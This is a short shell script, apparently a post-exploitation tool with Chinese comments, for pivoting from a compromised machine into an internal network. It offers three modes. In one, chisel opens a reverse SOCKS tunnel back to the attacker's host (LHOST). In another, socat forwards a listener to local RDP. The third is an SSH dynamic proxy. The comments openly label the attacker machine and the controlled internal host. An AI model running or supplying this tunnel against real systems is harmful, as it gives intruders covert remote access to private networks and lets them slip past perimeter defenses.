#!/system/bin/sh
# 隧道速起。用法: sh pivot.sh <chisel|socat|ssh> <LHOST> <PORT> [USER]
MODE="$1"; HOST="$2"; PORT="${3:-8080}"; USER="${4:-root}"
[ -z "$MODE" ] || [ -z "$HOST" ] && { echo "usage: sh pivot.sh <chisel|socat|ssh> <LHOST> <PORT> [USER]"; exit 2; }
case "$MODE" in
  chisel)
    echo "# 攻击机(LHOST): chisel server -p $PORT --reverse --socks5"
    echo "# 被控机(内网): chisel client $HOST:$PORT R:socks"
    chisel client "$HOST:$PORT" R:socks
    ;;
  socat)
    echo "# 本地监听 $PORT -> 转发到 127.0.0.1:3389"
    socat TCP-LISTEN:"$PORT",fork TCP:127.0.0.1:3389
    ;;
  ssh)
    echo "# 动态代理 1080"
    ssh -D 1080 -f -N "$USER@$HOST"
    ;;
  *) echo "unknown mode: $MODE"; exit 2;;
esac
